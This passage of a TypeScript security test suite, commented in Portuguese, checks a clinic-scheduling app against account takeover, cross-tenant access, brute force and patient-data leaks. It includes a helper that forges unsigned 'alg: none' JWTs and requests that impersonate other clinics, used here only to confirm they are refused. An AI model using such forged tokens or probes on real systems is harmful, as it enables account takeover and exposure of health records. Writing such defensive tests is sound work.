import test from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { dirname, join } from "node:path";
import { createApp } from "./index.ts";
import { makeTestDb } from "./test-db.ts";
import { TABELAS_DO_TENANT } from "./routes/auth.ts";
import { PRIVACIDADE_HTML } from "./routes/privacidade.ts";
import { LIMITE_CONSULTA, LIMITE_PUBLICO } from "./core/limite.ts";

// Proteções antes da venda no thelinkpays: um estranho que se cadastra
// nunca alcança os dados de outro consultório, e nenhuma rota aberta devolve
// prontuário, evolução, observação ou nome de paciente. Aqui o pedido vai
// SEM o token automático dos outros testes: cada chamada leva só o que o
// teste passa.

function proximoDiaUtil(dias = 1): string {
  const d = new Date();
  d.setDate(d.getDate() + dias);
  while (d.getDay() === 0 || d.getDay() === 6) d.setDate(d.getDate() + 1);
  return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, "0")}-${String(d.getDate()).padStart(2, "0")}`;
}

/** Segredo do suporte nos testes: o primeiro PIN do piloto só sai com ele. */
const SUPORTE = "segredo-do-suporte-com-mais-de-24-caracteres";
const PELO_SUPORTE = { "x-facin-suporte": SUPORTE };

function setup(envExtra: Record<string, unknown> = {}) {
  const { db, sqlite } = makeTestDb();
  const app = createApp();
  const env = { DB: db as never, FACIN_SUPORTE_TOKEN: SUPORTE, ...envExtra };
  const req = async (method: string, path: string, body?: unknown, headers: Record<string, string> = {}) => {
    const res = await app.request(path, {
      method,
      headers: { "content-type": "application/json", ...headers },
      ...(body === undefined ? {} : { body: JSON.stringify(body) }),
    }, env);
    return {
      status: res.status,
      headers: res.headers,
      body: (await res.json().catch(() => ({}))) as Record<string, any>,
    };
  };
  return { req, sqlite };
}

let contas = 0;
async function criarConsultorio(req: ReturnType<typeof setup>["req"], nome: string) {
  const n = ++contas;
  const email = `dono${n}@consultorio.com`;
  const r = await req("POST", "/api/auth/cadastro", {
    email, senha: "senha123", nome_psicologos: nome,
  }, { "cf-connecting-ip": `198.51.100.${n}` });
  assert.equal(r.status, 201, JSON.stringify(r.body));
  const tenant = r.body.tenant as string;
  return { tenant, email, auth: { authorization: `Bearer ${r.body.token}`, "x-facin-tenant": tenant } };
}

/** Uma sessão e um psicólogo do consultório. */
async function primeiros(req: ReturnType<typeof setup>["req"], tenant: string) {
  const s = await req("GET", `/api/public/sessoes?tenant=${tenant}`);
  const sessao = (s.body.sessoes.find((x: any) => x.name === "Terapia Individual") ?? s.body.sessoes[0]).id as number;
  const p = await req("GET", `/api/public/psicologos?tenant=${tenant}`);
  return { sessao, psicologo: p.body.psicologos[0].id as number };
}

function jwtSemAssinatura(payload: Record<string, unknown>): string {
  const b64 = (o: unknown) => Buffer.from(JSON.stringify(o)).toString("base64url");
  return `${b64({ alg: "none", typ: "JWT" })}.${b64(payload)}.`;
}

test("google: token forjado com o e-mail do dono não entra; sem GOOGLE_CLIENT_ID, 503", async (t) => {
  const original = globalThis.fetch;
  // O Google recusa o token forjado (tokeninfo responde 400).
  globalThis.fetch = (async () => new Response(JSON.stringify({ error: "invalid_token" }), { status: 400 })) as typeof fetch;
  t.after(() => { globalThis.fetch = original; });

  const desligado = setup();
  const semId = await desligado.req("POST", "/api/auth/google", {
    id_token: jwtSemAssinatura({ sub: "x", email: "qualquer@consultorio.com", email_verified: true }),
  });
  assert.equal(semId.status, 503);

  const { req, sqlite } = setup({ GOOGLE_CLIENT_ID: "cliente.apps.googleusercontent.com" });
  const vitima = await criarConsultorio(req, "Consultório da Vítima");
  const r = await req("POST", "/api/auth/google", {
    id_token: jwtSemAssinatura({ sub: "atacante", email: vitima.email, email_verified: true }),
  });
  assert.equal(r.status, 401);
  assert.equal(r.body.token, undefined);
  const conta = sqlite.prepare("SELECT google_sub FROM tenant_contas WHERE email = ?").get(vitima.email) as { google_sub: string };
  assert.equal(conta.google_sub, "", "o google_sub da vítima foi trocado por um token forjado");
});

test("setup: PIN de outro consultório dá 404; consultório cadastrado sem token não ganha PIN", async () => {
  const { req, sqlite } = setup();
  const naoExiste = await req("POST", "/api/owner/setup", { pin: "1234" }, { "x-facin-tenant": "consultorio-alheio" });
  assert.equal(naoExiste.status, 404);
  assert.equal(
    (sqlite.prepare("SELECT COUNT(*) as n FROM owner_auth WHERE tenant_id = 'consultorio-alheio'").get() as { n: number }).n,
    0, "o setup reservou o PIN de um consultório que ainda não existe",
  );
  const vitima = await criarConsultorio(req, "Consultório Alvo");
  const ataque = await req("POST", "/api/owner/setup", { pin: "123456" }, { "x-facin-tenant": vitima.tenant });
  assert.equal(ataque.status, 404);
  const row = sqlite.prepare("SELECT pin_hash FROM owner_auth WHERE tenant_id = ?").get(vitima.tenant) as { pin_hash: string };
  assert.equal(row.pin_hash, "", "o PIN do consultório foi gravado sem login");
  const login = await req("POST", "/api/owner/login", { pin: "1234" }, { "x-facin-tenant": vitima.tenant });
  assert.equal(login.status, 401);
  // Com a instalação já tendo acesso, o `default` também não cria PIN sem token.
  const piloto = await req("POST", "/api/owner/setup", { pin: "123456" }, PELO_SUPORTE);
  assert.equal(piloto.status, 404);
  // Logado na conta, o dono cria o PIN dele (uma vez).
  const doDono = await req("POST", "/api/owner/setup", { pin: "864213" }, vitima.auth);
  assert.equal(doDono.status, 200, JSON.stringify(doDono.body));
  assert.equal((await req("POST", "/api/owner/setup", { pin: "111111" }, vitima.auth)).status, 409);
  assert.equal((await req("POST", "/api/owner/login", { pin: "864213" }, { "x-facin-tenant": vitima.tenant })).status, 200);
});

test("guarda: sem token é 401 mesmo sem PIN; token de outro consultório também; Access e PIN global não abrem", async () => {
  const { req } = setup({
    // Resto do ambiente antigo: não abre mais nada.
    CF_ACCESS_TEAM_DOMAIN: "facin.cloudflareaccess.com",
    CF_ACCESS_AUD: "PREENCHER_APOS_ACCESS",
    FACIN_OWNER_PIN: "1234",
    FACIN_JWT_SECRET: "segredo-global-de-mais-de-16-caracteres",
  });
  assert.equal((await req("GET", "/api/owner/resumo")).status, 401);
  assert.equal((await req("GET", "/api/settings")).status, 401);
  assert.equal((await req("POST", "/api/owner/login", { pin: "1234" })).status, 401, "PIN global do Worker ainda entra");
  assert.equal((await req("POST", "/api/auth/access/token")).status, 401, "a entrada pelo Access continua aberta");
  const a = await criarConsultorio(req, "Consultório A");
  const b = await criarConsultorio(req, "Consultório B");
  assert.equal((await req("GET", "/api/owner/pacientes", undefined, { "x-facin-tenant": a.tenant })).status, 401);
  assert.equal((await req("GET", "/api/settings", undefined, { "x-facin-tenant": a.tenant })).status, 401);
  const cruzado = await req("GET", "/api/owner/pacientes", undefined, { authorization: b.auth.authorization, "x-facin-tenant": a.tenant });
  assert.equal(cruzado.status, 401);
  assert.equal((await req("GET", "/api/owner/pacientes", undefined, a.auth)).status, 200);
  // Só o token (sem header de tenant): o painel abre o consultório do token.
  assert.equal((await req("GET", "/api/owner/pacientes", undefined, { authorization: a.auth.authorization })).status, 200);
});

test("limite: 5 PINs errados bloqueiam o 6º, até o certo; senha e cadastro também", async () => {
  const { req } = setup();
  assert.equal((await req("POST", "/api/owner/setup", { pin: "246802" }, PELO_SUPORTE)).status, 200);
  for (let i = 0; i < 5; i++) {
    const r = await req("POST", "/api/owner/login", { pin: "1111" }, { "cf-connecting-ip": "203.0.113.9" });
    assert.equal(r.status, 401);
  }
  const bloqueado = await req("POST", "/api/owner/login", { pin: "246802" }, { "cf-connecting-ip": "203.0.113.10" });
  assert.equal(bloqueado.status, 429);
  assert.match(String(bloqueado.body.error), /tentativas|minuto/i);

  const conta = await criarConsultorio(req, "Consultório Senha");
  for (let i = 0; i < 5; i++) {
    assert.equal((await req("POST", "/api/auth/login", { email: conta.email, senha: "errada99" })).status, 401);
  }
  assert.equal((await req("POST", "/api/auth/login", { email: conta.email, senha: "senha123" })).status, 429);

  for (let i = 0; i < 5; i++) {
    const r = await req("POST", "/api/auth/cadastro", { email: `spam${i}@x.com`, senha: "senha123", nome_psicologos: `Spam ${i}` }, { "cf-connecting-ip": "203.0.113.50" });
    assert.equal(r.status, 201);
  }
  const sexto = await req("POST", "/api/auth/cadastro", { email: "spam9@x.com", senha: "senha123", nome_psicologos: "Spam 9" }, { "cf-connecting-ip": "203.0.113.50" });
  assert.equal(sexto.status, 429);
});

test("pbkdf2: PIN e senha no hash antigo entram e são refeitos em PBKDF2", async () => {
  const { req, sqlite } = setup();
  const conta = await criarConsultorio(req, "Consultório Hash");
  const sal = "abcd";
  const legado = async (v: string) => {
    const dig = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(`${sal}:${v}`));
    return `${sal}$${Buffer.from(dig).toString("hex")}`;
  };
  sqlite.prepare("UPDATE tenant_contas SET senha_hash = ? WHERE email = ?").run(await legado("senha123"), conta.email);
  const r = await req("POST", "/api/auth/login", { email: conta.email, senha: "senha123" });
  assert.equal(r.status, 200, JSON.stringify(r.body));
  const novo = sqlite.prepare("SELECT senha_hash FROM tenant_contas WHERE email = ?").get(conta.email) as { senha_hash: string };
  assert.match(novo.senha_hash, /^pbkdf2\$/);

  sqlite.prepare("UPDATE owner_auth SET pin_hash = ? WHERE tenant_id = ?").run(await legado("4321"), conta.tenant);
  const pin = await req("POST", "/api/owner/login", { pin: "4321" }, { "x-facin-tenant": conta.tenant });
  assert.equal(pin.status, 200, JSON.stringify(pin.body));
  const pinNovo = sqlite.prepare("SELECT pin_hash FROM owner_auth WHERE tenant_id = ?").get(conta.tenant) as { pin_hash: string };
  assert.match(pinNovo.pin_hash, /^pbkdf2\$/);
});

test("isolamento: psicólogo e agendamento de outro consultório são recusados e nomes alheios não vazam", async () => {
  const { req, sqlite } = setup();
  const a = await criarConsultorio(req, "Consultório Isola A");
  const b = await criarConsultorio(req, "Consultório Isola B");
  const doA = await primeiros(req, a.tenant);
  const doB = await primeiros(req, b.tenant);
  sqlite.prepare("UPDATE psicologos SET name = 'Psicologa Secreta' WHERE id = ?").run(doB.psicologo);
  const data = proximoDiaUtil();
  const marcado = await req("POST", `/api/public/agendamentos?tenant=${a.tenant}`, {
    nome: "Paciente A", telefone: "(81) 99999-1000", sessao_id: doA.sessao, psicologo_id: doA.psicologo,
    data, hora: "08:00", termo_aceito: true,
  });
  assert.equal(marcado.status, 201, JSON.stringify(marcado.body));
  const remarcar = await req("POST", `/api/public/agendamentos/${marcado.body.identifier}/remarcar?tenant=${a.tenant}`, {
    telefone: "(81) 99999-1000", data, hora: "10:00", psicologo_id: doB.psicologo,
  });
  assert.equal(remarcar.status, 400);
  const salvo = sqlite.prepare("SELECT psicologo_id FROM agendamentos WHERE identifier = ? AND tenant_id = ?")
    .get(marcado.body.identifier, a.tenant) as { psicologo_id: number };
  assert.equal(salvo.psicologo_id, doA.psicologo);

  // Evolução ligada a um agendamento de outro consultório é recusada.
  const deB = await req("POST", `/api/public/agendamentos?tenant=${b.tenant}`, {
    nome: "Paciente B", telefone: "(81) 99999-2000", sessao_id: doB.sessao, psicologo_id: doB.psicologo,
    data, hora: "08:00", termo_aceito: true,
  });
  assert.equal(deB.status, 201);
  const idB = (sqlite.prepare("SELECT id FROM agendamentos WHERE identifier = ?").get(deB.body.identifier) as { id: number }).id;
  const pacienteA = (sqlite.prepare("SELECT paciente_id FROM agendamentos WHERE identifier = ?").get(marcado.body.identifier) as { paciente_id: number }).paciente_id;
  const evo = await req("POST", `/api/owner/pacientes/${pacienteA}/evolucoes`, { agendamento_id: idB, anotacao: "x" }, a.auth);
  assert.equal(evo.status, 404);

  // Uma linha antiga que aponte para o psicólogo de B não mostra o nome dele no painel de A.
  sqlite.prepare("UPDATE agendamentos SET psicologo_id = ? WHERE identifier = ? AND tenant_id = ?")
    .run(doB.psicologo, marcado.body.identifier, a.tenant);
  const lista = await req("GET", "/api/owner/agendamentos", undefined, a.auth);
  assert.equal(lista.status, 200);
  assert.ok(!JSON.stringify(lista.body).includes("Psicologa Secreta"), "nome do psicólogo de outro consultório vazou");
  const doDia = await req("GET", `/api/owner/agendamentos?data=${data}`, undefined, a.auth);
  assert.ok(!JSON.stringify(doDia.body).includes("Psicologa Secreta"), "nome vazou na agenda do dia");
  const caixa = await req("GET", `/api/owner/caixa?data=${data}`, undefined, a.auth);
  assert.ok(!JSON.stringify(caixa.body).includes("Psicologa Secreta"), "nome vazou no caixa");
});

test("público: prontuário, evolução, observações e nomes de paciente nunca saem pelas rotas abertas", async () => {
  const { req, sqlite } = setup();
  const loja = await criarConsultorio(req, "Consultório Privado");
  const { sessao, psicologo } = await primeiros(req, loja.tenant);
  const telefone = "(81) 98888-7777";
  const primeira = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Maria Sigilo", telefone, sessao_id: sessao, psicologo_id: psicologo,
    data: proximoDiaUtil(), hora: "09:00", termo_aceito: true, observacoes: "nota-privada-do-paciente",
  });
  assert.equal(primeira.status, 201, JSON.stringify(primeira.body));
  // O psicólogo registra prontuário e evolução no painel.
  const paciente = sqlite.prepare("SELECT id FROM pacientes WHERE tenant_id = ? AND phone = '81988887777'").get(loja.tenant) as { id: number };
  const pront = await req("PUT", `/api/owner/pacientes/${paciente.id}/prontuario`, {
    queixa_principal: "queixa-sigilosa", historico: "historico-sigiloso", observacoes: "obs-do-prontuario",
  }, loja.auth);
  assert.equal(pront.status, 200, JSON.stringify(pront.body));
  const evo = await req("POST", `/api/owner/pacientes/${paciente.id}/evolucoes`, { anotacao: "evolucao-sigilosa" }, loja.auth);
  assert.equal(evo.status, 201);

  const proibidos = [
    "queixa-sigilosa", "historico-sigiloso", "obs-do-prontuario", "evolucao-sigilosa",
    "nota-privada-do-paciente", "observacoes", "Maria Sigilo", "81988887777", "paciente_id",
    "forma_pagamento", "comissao_valor",
  ];
  const semVazamento = (onde: string, corpo: unknown) => {
    const texto = JSON.stringify(corpo);
    for (const p of proibidos) assert.ok(!texto.includes(p), `${onde} vazou ${p}`);
  };
  semVazamento("agendamento público", primeira.body.booking);

  // Só o telefone não basta para consultar: descobrir que alguém é paciente já é dado de saúde.
  const soTelefone = await req("GET", `/api/public/meus-agendamentos?telefone=81988887777&tenant=${loja.tenant}`);
  assert.equal(soTelefone.status, 400);
  assert.equal(soTelefone.body.agendamentos, undefined);
  const codigoErrado = await req("GET", `/api/public/meus-agendamentos?telefone=81988887777&codigo=SES-999-2222222&tenant=${loja.tenant}`);
  assert.deepEqual(codigoErrado.body.agendamentos, []);
  const meus = await req("GET", `/api/public/meus-agendamentos?telefone=81988887777&codigo=${primeira.body.identifier}&tenant=${loja.tenant}`);
  assert.equal(meus.status, 200);
  assert.equal(meus.body.agendamentos.length, 1);
  assert.equal(meus.body.agendamentos[0].identifier, primeira.body.identifier);
  semVazamento("meus-agendamentos", meus.body);

  // Quem digita o telefone de outra pessoa não troca o nome dela nem lê nada.
  const intrusa = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Intrusa", telefone, sessao_id: sessao, psicologo_id: psicologo,
    data: proximoDiaUtil(), hora: "14:00", termo_aceito: true,
  });
  assert.equal(intrusa.status, 201, JSON.stringify(intrusa.body));
  semVazamento("agendamento público", intrusa.body);
  const nome = sqlite.prepare("SELECT name FROM pacientes WHERE id = ?").get(paciente.id) as { name: string };
  assert.equal(nome.name, "Maria Sigilo", "a agenda pública trocou o nome do paciente");

  // Horário ocupado (409) não diz quem ocupa.
  const ocupado = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Outra Pessoa", telefone: "(81) 97777-1234", sessao_id: sessao, psicologo_id: 0,
    data: proximoDiaUtil(), hora: "09:00", termo_aceito: true,
  });
  semVazamento("conflito", ocupado.body);

  const remarcado = await req("POST", `/api/public/agendamentos/${primeira.body.identifier}/remarcar?tenant=${loja.tenant}`, {
    telefone, data: proximoDiaUtil(), hora: "11:00",
  });
  assert.equal(remarcado.status, 200, JSON.stringify(remarcado.body));
  semVazamento("remarcar", remarcado.body);

  // Sem o código certo, o telefone sozinho não remarca nem cancela.
  const semCodigo = await req("POST", `/api/public/agendamentos/SES-999-2222222/cancelar?tenant=${loja.tenant}`, { telefone });
  assert.equal(semCodigo.status, 404);
  const outroTelefone = await req("POST", `/api/public/agendamentos/${primeira.body.identifier}/cancelar?tenant=${loja.tenant}`, {
    telefone: "(81) 91111-2222",
  });
  assert.equal(outroTelefone.status, 404);

  // Nenhuma rota pública lista pacientes, prontuário ou evolução.
  for (const caminho of ["/api/public/consultorio", "/api/public/sessoes", "/api/public/psicologos", "/api/public/pacotes", "/api/public/tenant", "/api/public/auth-config"]) {
    semVazamento(caminho, (await req("GET", `${caminho}?tenant=${loja.tenant}`)).body);
  }
  for (const caminho of [`/api/owner/pacientes/${paciente.id}/prontuario`, `/api/owner/pacientes/${paciente.id}/evolucoes`, `/api/owner/pacientes/${paciente.id}/exportar`]) {
    assert.equal((await req("GET", `${caminho}?tenant=${loja.tenant}`)).status, 401, `${caminho} abre sem token`);
  }
});

test("consentimento: só o próprio paciente aceita o termo, com data e hora; o painel nunca aceita por ele", async () => {
  const { req, sqlite } = setup();
  const loja = await criarConsultorio(req, "Consultório Termo");
  const { sessao, psicologo } = await primeiros(req, loja.tenant);
  const termo = (identifier: string) => sqlite.prepare(
    "SELECT termo_aceito, termo_aceito_em FROM agendamentos WHERE identifier = ?",
  ).get(identifier) as { termo_aceito: number; termo_aceito_em: string };

  // Agenda pública: sem marcar o termo, não agenda. Marcado, grava quando.
  const semTermo = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Paciente Termo", telefone: "(81) 96666-1111", sessao_id: sessao, psicologo_id: psicologo,
    data: proximoDiaUtil(), hora: "08:00",
  });
  assert.equal(semTermo.status, 400);
  const comTermo = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Paciente Termo", telefone: "(81) 96666-1111", sessao_id: sessao, psicologo_id: psicologo,
    data: proximoDiaUtil(), hora: "08:00", termo_aceito: true,
  });
  assert.equal(comTermo.status, 201);
  assert.equal(termo(comTermo.body.identifier).termo_aceito, 1);
  assert.match(termo(comTermo.body.identifier).termo_aceito_em, /^\d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2}$/);

  // Pelo painel, mesmo mandando termo_aceito: true, o termo nasce pendente.
  const peloPainel = await req("POST", "/api/owner/agendamentos", {
    nome: "Paciente Painel", telefone: "(81) 96666-2222", sessao_id: sessao, psicologo_id: psicologo,
    data: proximoDiaUtil(), hora: "10:00", termo_aceito: true,
  }, loja.auth);
  assert.equal(peloPainel.status, 201, JSON.stringify(peloPainel.body));
  assert.deepEqual({ ...termo(peloPainel.body.identifier) }, { termo_aceito: 0, termo_aceito_em: "" });

  // O paciente aceita depois, pelo link que o consultório manda: código,
  // telefone e a chave do termo, que só o painel mostra.
  const lista = await req("GET", `/api/owner/agendamentos?tenant=${loja.tenant}`, undefined, loja.auth);
  const chave = lista.body.agendamentos.find((b: any) => b.identifier === peloPainel.body.identifier).termo_chave as string;
  assert.match(chave, /^[0-9a-f]{32}$/);
  assert.equal(JSON.stringify(peloPainel.body).includes(chave), false);
  const naoMarcou = await req("POST", `/api/public/agendamentos/${peloPainel.body.identifier}/termo?tenant=${loja.tenant}`, {
    telefone: "(81) 96666-2222", chave,
  });
  assert.equal(naoMarcou.status, 400);
  const outro = await req("POST", `/api/public/agendamentos/${peloPainel.body.identifier}/termo?tenant=${loja.tenant}`, {
    telefone: "(81) 96666-1111", termo_aceito: true, chave,
  });
  assert.equal(outro.status, 404);
  const semChave = await req("POST", `/api/public/agendamentos/${peloPainel.body.identifier}/termo?tenant=${loja.tenant}`, {
    telefone: "(81) 96666-2222", termo_aceito: true,
  });
  assert.equal(semChave.status, 400);
  const chaveErrada = await req("POST", `/api/public/agendamentos/${peloPainel.body.identifier}/termo?tenant=${loja.tenant}`, {
    telefone: "(81) 96666-2222", termo_aceito: true, chave: "0".repeat(32),
  });
  assert.equal(chaveErrada.status, 404);
  assert.equal(termo(peloPainel.body.identifier).termo_aceito, 0);
  const aceito = await req("POST", `/api/public/agendamentos/${peloPainel.body.identifier}/termo?tenant=${loja.tenant}`, {
    telefone: "(81) 96666-2222", termo_aceito: true, chave,
  });
  assert.equal(aceito.status, 200);
  assert.equal(aceito.body.booking.termo_aceito, undefined, "a resposta pública não diz o estado do termo");
  assert.equal(termo(peloPainel.body.identifier).termo_aceito, 1);
  assert.notEqual(termo(peloPainel.body.identifier).termo_aceito_em, "");
  const origem = sqlite.prepare("SELECT termo_origem FROM agendamentos WHERE identifier = ?").get(peloPainel.body.identifier) as { termo_origem: string };
  assert.equal(origem.termo_origem, "link_do_consultorio");
});

test("titular: o dono exporta tudo de um paciente e apaga o paciente com todos os registros", async () => {
  const { req, sqlite } = setup();
  const a = await criarConsultorio(req, "Consultório Titular A");
  const b = await criarConsultorio(req, "Consultório Titular B");
  const doA = await primeiros(req, a.tenant);
  const doB = await primeiros(req, b.tenant);
  const agendar = (tenant: string, ids: { sessao: number; psicologo: number }, nome: string, telefone: string, hora: string) =>
    req("POST", `/api/public/agendamentos?tenant=${tenant}`, {
      nome, telefone, sessao_id: ids.sessao, psicologo_id: ids.psicologo,
      data: proximoDiaUtil(), hora, termo_aceito: true, observacoes: `obs de ${nome}`,
    });
  const alvo = await agendar(a.tenant, doA, "Paciente Alvo", "(81) 95555-0001", "08:00");
  const outro = await agendar(a.tenant, doA, "Paciente Fica", "(81) 95555-0002", "10:00");
  const deB = await agendar(b.tenant, doB, "Paciente de B", "(81) 95555-0003", "08:00");
  for (const r of [alvo, outro, deB]) assert.equal(r.status, 201, JSON.stringify(r.body));
  const pacienteDe = (identifier: string) =>
    (sqlite.prepare("SELECT paciente_id FROM agendamentos WHERE identifier = ?").get(identifier) as { paciente_id: number }).paciente_id;
  const pAlvo = pacienteDe(alvo.body.identifier);
  const pFica = pacienteDe(outro.body.identifier);
  const pB = pacienteDe(deB.body.identifier);
  const idAlvo = (sqlite.prepare("SELECT id FROM agendamentos WHERE identifier = ?").get(alvo.body.identifier) as { id: number }).id;
  assert.equal((await req("PUT", `/api/owner/pacientes/${pAlvo}/prontuario`, { queixa_principal: "queixa do alvo" }, a.auth)).status, 200);
  assert.equal((await req("POST", `/api/owner/pacientes/${pAlvo}/evolucoes`, { agendamento_id: idAlvo, anotacao: "evolução do alvo" }, a.auth)).status, 201);
  assert.equal((await req("PUT", `/api/owner/pacientes/${pFica}/prontuario`, { queixa_principal: "queixa de quem fica" }, a.auth)).status, 200);
  // A agenda pública já gerou os lembretes (com nome e horário) do agendamento.
  assert.ok((sqlite.prepare("SELECT COUNT(*) as n FROM lembretes_fila WHERE agendamento_id = ?").get(idAlvo) as { n: number }).n > 0);

  // Exportar: só com o token do próprio consultório.
  assert.equal((await req("GET", `/api/owner/pacientes/${pAlvo}/exportar`, undefined, { "x-facin-tenant": a.tenant })).status, 401);
  assert.equal((await req("GET", `/api/owner/pacientes/${pAlvo}/exportar`, undefined, { authorization: b.auth.authorization, "x-facin-tenant": a.tenant })).status, 401);
  assert.equal((await req("GET", `/api/owner/pacientes/${pAlvo}/exportar`, undefined, b.auth)).status, 404, "B exportou paciente de A");
  const exp = await req("GET", `/api/owner/pacientes/${pAlvo}/exportar`, undefined, a.auth);
  assert.equal(exp.status, 200, JSON.stringify(exp.body));
  assert.match(String(exp.headers.get("content-disposition")), /attachment; filename="paciente-\d+\.json"/);
  assert.equal(exp.body.paciente.name, "Paciente Alvo");
  assert.equal(exp.body.prontuario.queixa_principal, "queixa do alvo");
  assert.equal(exp.body.evolucoes.length, 1);
  assert.equal(exp.body.evolucoes[0].anotacao, "evolução do alvo");
  assert.equal(exp.body.agendamentos.length, 1);
  assert.equal(exp.body.agendamentos[0].observacoes, "obs de Paciente Alvo");
  const texto = JSON.stringify(exp.body);
  assert.ok(!texto.includes("queixa de quem fica") && !texto.includes("Paciente Fica") && !texto.includes("Paciente de B"), "a exportação levou dado de outro paciente");

  // Apagar: B não apaga paciente de A; sem token, 401.
  assert.equal((await req("DELETE", `/api/owner/pacientes/${pAlvo}`, undefined, b.auth)).status, 404);
  assert.equal((await req("DELETE", `/api/owner/pacientes/${pB}`, undefined, a.auth)).status, 404);
  assert.equal((await req("DELETE", `/api/owner/pacientes/${pAlvo}`, undefined, { "x-facin-tenant": a.tenant })).status, 401);
  const conta = (tabela: string, coluna: string, id: number) =>
    (sqlite.prepare(`SELECT COUNT(*) as n FROM ${tabela} WHERE ${coluna} = ?`).get(id) as { n: number }).n;
  assert.equal(conta("pacientes", "id", pAlvo), 1);
  assert.equal(conta("pacientes", "id", pB), 1);

  const apagado = await req("DELETE", `/api/owner/pacientes/${pAlvo}`, undefined, a.auth);
  assert.equal(apagado.status, 200, JSON.stringify(apagado.body));
  assert.equal(conta("pacientes", "id", pAlvo), 0);
  assert.equal(conta("prontuarios", "paciente_id", pAlvo), 0);
  assert.equal(conta("evolucoes", "paciente_id", pAlvo), 0);
  assert.equal(conta("agendamentos", "paciente_id", pAlvo), 0);
  assert.equal(conta("lembretes_fila", "agendamento_id", idAlvo), 0);
  // Os outros pacientes (deste e do outro consultório) ficam.
  assert.equal(conta("pacientes", "id", pFica), 1);
  assert.equal(conta("prontuarios", "paciente_id", pFica), 1);
  assert.equal(conta("agendamentos", "paciente_id", pFica), 1);
  assert.equal(conta("agendamentos", "paciente_id", pB), 1);
  assert.equal((await req("GET", `/api/owner/pacientes/${pAlvo}/exportar`, undefined, a.auth)).status, 404);
});

test("pix: consultório cadastrado nunca usa o Pix do Worker; usa o dele", async () => {
  const { req } = setup({ FACIN_PIX_CHAVE: "123e4567-e89b-12d3-a456-426614174000", FACIN_PIX_NOME: "FACIN", FACIN_PIX_CIDADE: "RECIFE", FACIN_SHOP_NAME: "Consultório Piloto" });
  const loja = await criarConsultorio(req, "Consultório Pix");
  assert.equal((await req("PUT", "/api/settings", { sinal_tipo: "fixo", sinal_valor: 10 }, loja.auth)).status, 200);
  const { sessao, psicologo } = await primeiros(req, loja.tenant);
  const agendar = (hora: string, telefone: string) => req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Paciente Pix", telefone, sessao_id: sessao, psicologo_id: psicologo,
    data: proximoDiaUtil(), hora, termo_aceito: true,
  });
  const semPix = await agendar("08:00", "(81) 97777-0001");
  assert.equal(semPix.status, 201, JSON.stringify(semPix.body));
  assert.equal(semPix.body.pix_payload, "", "não pode cair no Pix do Worker");
  const vitrine = await req("GET", `/api/public/consultorio?tenant=${loja.tenant}`);
  assert.equal(vitrine.body.pix.configurado, false);
  assert.equal(vitrine.body.nome, "Consultório Pix", "o nome do Worker apareceu na vitrine de outro consultório");

  assert.equal((await req("PUT", "/api/settings", { pix_chave: "chave errada" }, loja.auth)).status, 400);
  const salvo = await req("PUT", "/api/settings", { pix_chave: "dono@consultoriopix.com", pix_nome: "Consultorio Pix", pix_cidade: "RECIFE" }, loja.auth);
  assert.equal(salvo.status, 200, JSON.stringify(salvo.body));
  const comPix = await agendar("10:00", "(81) 97777-0002");
  assert.equal(comPix.status, 201);
  assert.ok(String(comPix.body.pix_payload).includes("dono@consultoriopix.com"));
  assert.ok(!String(comPix.body.pix_payload).includes("123e4567"));
});

test("identificador: agendamentos ao mesmo tempo não repetem o SES-N nem dão erro", async () => {
  const { req } = setup();
  const a = await criarConsultorio(req, "Consultório Um");
  const b = await criarConsultorio(req, "Consultório Dois");
  const doA = await primeiros(req, a.tenant);
  const doB = await primeiros(req, b.tenant);
  const data = proximoDiaUtil();
  const horas = ["08:00", "10:00", "12:00", "14:00", "16:00", "18:00"];
  const pedidos = horas.flatMap((hora, i) => [a, b].map((loja, j) => {
    const ids = loja === a ? doA : doB;
    return req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
      nome: `Paciente ${i}${j}`, telefone: `(81) 96666-00${i}${j}`, sessao_id: ids.sessao,
      psicologo_id: ids.psicologo, data, hora, termo_aceito: true,
    });
  }));
  const respostas = await Promise.all(pedidos);
  for (const r of respostas) assert.equal(r.status, 201, JSON.stringify(r.body));
  const ids = respostas.map((r) => r.body.identifier as string);
  assert.equal(new Set(ids).size, ids.length, `identificadores repetidos: ${ids.join(", ")}`);
});

test("plano: o dono não marca o pago pelo painel", async () => {
  const { req } = setup();
  const loja = await criarConsultorio(req, "Consultório Plano");
  for (const metodo of ["POST", "PUT", "PATCH"]) {
    const dono = await req(metodo, "/api/owner/plano", { plano: "pago" }, loja.auth);
    assert.equal(dono.status, 403);
  }
  assert.equal((await req("GET", "/api/owner/plano", undefined, loja.auth)).body.plano, "gratis");
});

test("endereço: troca uma vez só, leva TODAS as tabelas (prontuários e evoluções inclusos), e não troca no plano pago", async () => {
  // A lista de tabelas movidas cobre toda tabela com tenant_id do schema.
  const here = dirname(fileURLToPath(import.meta.url));
  const schema = readFileSync(join(here, "schema.sql"), "utf-8");
  const comTenant = [...schema.matchAll(/CREATE TABLE IF NOT EXISTS (\w+) \(([\s\S]*?)\n\);/g)]
    .filter((m) => /\btenant_id\b/.test(m[2])).map((m) => m[1]).filter((t) => t !== "tenants");
  assert.deepEqual([...comTenant].sort(), [...TABELAS_DO_TENANT].sort(), "tabela com tenant_id fora da troca de endereço");

  const { req, sqlite } = setup();
  const loja = await criarConsultorio(req, "Consultório Endereço");
  const { sessao, psicologo } = await primeiros(req, loja.tenant);
  const r = await req("POST", `/api/public/agendamentos?tenant=${loja.tenant}`, {
    nome: "Paciente", telefone: "(81) 95555-0000", sessao_id: sessao, psicologo_id: psicologo,
    data: proximoDiaUtil(), hora: "08:00", termo_aceito: true,
  });
  assert.equal(r.status, 201);
  const pacienteId = (sqlite.prepare("SELECT paciente_id FROM agendamentos WHERE identifier = ?").get(r.body.identifier) as { paciente_id: number }).paciente_id;
